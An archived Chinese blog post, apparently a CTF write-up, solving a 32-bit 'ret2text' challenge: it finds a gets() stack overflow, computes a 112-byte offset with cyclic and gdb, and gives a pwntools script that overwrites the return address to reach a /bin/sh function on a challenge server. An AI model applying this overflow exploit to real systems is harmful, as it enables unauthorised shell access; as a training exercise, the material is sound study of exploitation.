---
title: 【Pwn】利用cyclic黑盒测试ret2text
author: woodwhale
blog_name: WoodWhale's Blog
blog_url: https://www.woodwhale.cn/
source_url: https://www.woodwhale.cn/ctfret2text
published_at: '2021-04-17'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags: []
summary: ret2text应该是除了nc最简单的pwn吧...
license: 版权归原作者所有
content_hash: sha256:24579324dbb178538693fdb39cc9167b77e0b66c22531e9b9b4b2dcd3e1cdf88
---

> **原文标题**：【Pwn】利用cyclic黑盒测试ret2text
> **作者 / 博客**：woodwhale（[WoodWhale's Blog](https://www.woodwhale.cn/)）
> **原文链接**：<https://www.woodwhale.cn/ctfret2text>
> **发布日期**：2021-04-17 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# pwn ret2text

题目链接：[ret2text](http://sec.zjnu.edu.cn/challenges#ret2text)

参考博客：[CTF Wiki 基本 ROP](https://ctf-wiki.org/pwn/linux/stackoverflow/basic-rop/)

参考视频：[【CTF】Linux PWN入门 Bamboofox社课系列](https://www.bilibili.com/video/av43948832/)

## 0x01

下载ret2text文件，复制到 翔哥的van美pwn机 中

![](./images/01.webp)

 查看保护机制

![](./images/02.webp)

```
Arch:    i386-32-little //文件为32位程序

RELRO:    Partial RELRO

Stack:    No canary found    //未开启canary保护

NX:      NX enabled    //开启了栈不可执行保护

PIE:      No PIE (0x8048000)    //未开启地址无关可执行
```

## 0x02

查看到文件为32位，拖入32位IDA中 找到main函数

![](./images/03.webp)

 发现有gets，那么肯定有栈溢出漏洞。

继续查找文件，发现secure，其中有/bin/sh

![](./images/04.webp)

按shift后再按空格找到secure的地址

![](./images/05.webp)

 这个地址中的任意一个就行了 先写一部分脚本

```python
# io = process('./ret2text')
io = remote('node2.zjnuoj.com',38069)
success_addr = 0x0804863A
payload =   + p32(success_addr)
io.sendline(payload)
io.interactive()
```

## 0x03

找到需要返回的地址后，我们要寻找偏移量了。

使用cyclic生成字符队列 使用gdb工具，打开ret2text run运行 输入刚刚生成的字符串

![](./images/06.webp)

找到invalid address **0x62616164**

![](./images/07.webp)

使用**cyclic -l** 计算字符串偏移量 发现偏移了112位

![](./images/08.webp)

## 0x04

找到偏移量和返回的地址直接写脚本

```python
from pwn import *
# io = process('./ret2text')
io = remote('node2.zjnuoj.com',38069)
success_addr = 0x0804863A
payload = 'a' * 112  + p32(success_addr)
io.sendline(payload)
io.interactive()
```

打开终端运行脚本

成功连接

使用ls查看目录

发现flag

直接cat flag

拿下！

![](./images/09.webp)
